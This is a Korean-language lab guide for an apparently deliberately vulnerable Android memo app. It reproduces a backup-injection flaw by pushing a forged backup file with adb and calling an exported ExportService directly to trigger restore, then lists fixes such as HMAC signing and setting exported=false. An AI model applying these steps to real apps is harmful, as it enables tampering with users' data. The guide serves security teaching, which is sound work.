# 백업/복원 취약점 테스트 가이드

## 1. 정상 흐름 테스트
1. 앱에서 메모 2~3개 작성
2. 설정 > "데이터 내보내기" 클릭 -> backup 파일 생성 확인
   adb shell run-as com.example.vulnmemo cat \
     /sdcard/Android/data/com.example.vulnmemo/files/vulnmemo_export.txt
3. 앱 내 메모를 모두 삭제
4. 설정 > "백업 복원" 클릭 -> 메모가 되돌아오는지 확인


## 2. 취약점 재현: 조작된 백업 파일 주입
1. 아래와 같은 형식으로 조작된 백업 파일을 로컬에서 작성한다.

   제목: 관리자 계정 정보
   내용: 조작된 데이터가 주입되었습니다 (공격 시연용)
   작성시각: 1234567890
   ----

2. adb push로 해당 파일을 backup 경로에 덮어쓴다.
   adb push fake_backup.txt \
     /sdcard/Android/data/com.example.vulnmemo/files/vulnmemo_export.txt

3. ADB로 직접 restore 액션을 호출한다 (앱 UI를 거치지 않음).
   adb shell am startservice -n com.example.vulnmemo/.service.ExportService \
       --es action restore \
       --es export_path /sdcard/Android/data/com.example.vulnmemo/files/vulnmemo_export.txt

4. 앱을 열어 메모 목록에 조작된 메모가 그대로 추가되었는지 확인한다.


## 3. 학습 포인트
- 백업 파일의 서명/체크섬 검증이 없으면, 공격자가 조작한 데이터를 정상 복원 절차인 것처럼 주입할 수 있다.
- ExportService가 exported=true이기 때문에, 앱 UI를 거치지 않고도 임의 시점에 restore를 트리거할 수 있다.
- 개선 방향: 백업 파일에 HMAC 서명 추가, 복원 시 서명 검증, ExportService를 exported=false로 변경하거나 커스텀 권한(permission) 요구.